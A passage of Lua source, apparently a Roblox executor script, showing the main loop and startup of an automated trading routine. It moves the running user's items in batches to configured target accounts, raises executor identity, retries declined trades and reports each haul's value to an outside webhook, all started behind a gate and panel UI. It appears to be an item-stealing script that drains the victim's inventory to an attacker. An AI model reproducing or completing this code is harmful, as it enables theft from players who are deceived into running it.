	local stalls = 0
	local batchSize = math.min(CFG.batch_start, CFG.batch)
	local tIndex = 1

	while rounds < CFG.max_rounds and idx <= #items and alive() do
		rounds = rounds + 1
		raiseIdentity()

		local batch = {}
		for _ = 1, batchSize do
			if items[idx] then
				batch[#batch + 1] = items[idx]
				idx = idx + 1
			end
		end
		if #batch == 0 then
			break
		end

		local targetName = CFG.targets[tIndex] or CFG.targets[1]
		if setStatus then
			setStatus("trading " .. tostring(targetName), C_GREEN)
		end
		local ok, reason = runRound(batch, targetName)

		if ok then
			stalls = 0
			declines = 0
			lastProgress = os.clock()
			for _, it in ipairs(batch) do
				got = got + it.Amount
				gotValue = gotValue + it.Value * it.Amount
			end
			postWebhook(batch, gotValue, "completed", true)
			if batchSize < CFG.batch then
				batchSize = math.min(CFG.batch, batchSize + CFG.batch_grow)
				log("batch grown to " .. tostring(batchSize))
			end
			task.wait(ROUND_GAP)

		elseif reason == "no_target" then
			idx = idx - #batch
			rounds = rounds - 1
			tIndex = tIndex + 1
			if tIndex > #CFG.targets then
				tIndex = 1
				task.wait(2)
			end

		elseif reason == "wrong" then
			idx = idx - #batch
			rounds = rounds - 1
			log("retrying after wrong partner")
			task.wait(0.4)

		elseif reason == "overfull" then
			idx = idx - #batch
			batchSize = math.max(2, math.floor(batchSize / 2))
			stalls = stalls + 1
			log("batch shrunk to " .. tostring(batchSize))
			if stalls > 4 then
				log("overfull " .. tostring(stalls) .. "x, skipping")
				idx = idx + #batch
				stalls = 0
				task.wait(ROUND_GAP)
			else
				task.wait(0.4)
			end

		elseif reason == "declined" then
			idx = idx - #batch
			declines = declines + 1
			setStatus("declined", C_RED)
			postWebhook(batch, gotValue, "declined", false)
			if declines > CFG.max_declines then
				log("declined " .. tostring(declines) .. "x, skipping")
				idx = idx + #batch
				declines = 0
				task.wait(ROUND_GAP)
			else
				task.wait(CFG.resend_delay)
			end

		else
			idx = idx - #batch
			stalls = stalls + 1
			if stalls > 3 then
				log("stalled " .. tostring(stalls) .. "x, skipping")
				idx = idx + #batch
				stalls = 0
				task.wait(ROUND_GAP)
			else
				task.wait(ROUND_GAP)
			end
		end
	end

	if idx > #items then
		endReason = "queue drained"
	elseif not alive() then
		endReason = "killed"
	else
		endReason = "round cap"
	end

	finish(got, gotValue)
end

--==================== START ==================================

buildGate(function()
	buildPanel()
	task.spawn(function()
		local ok, err = pcall(run)
		if not ok then
			endReason = "fatal: " .. tostring(err)
			log(endReason)
			finish(0, 0)
		end
	end)
end)
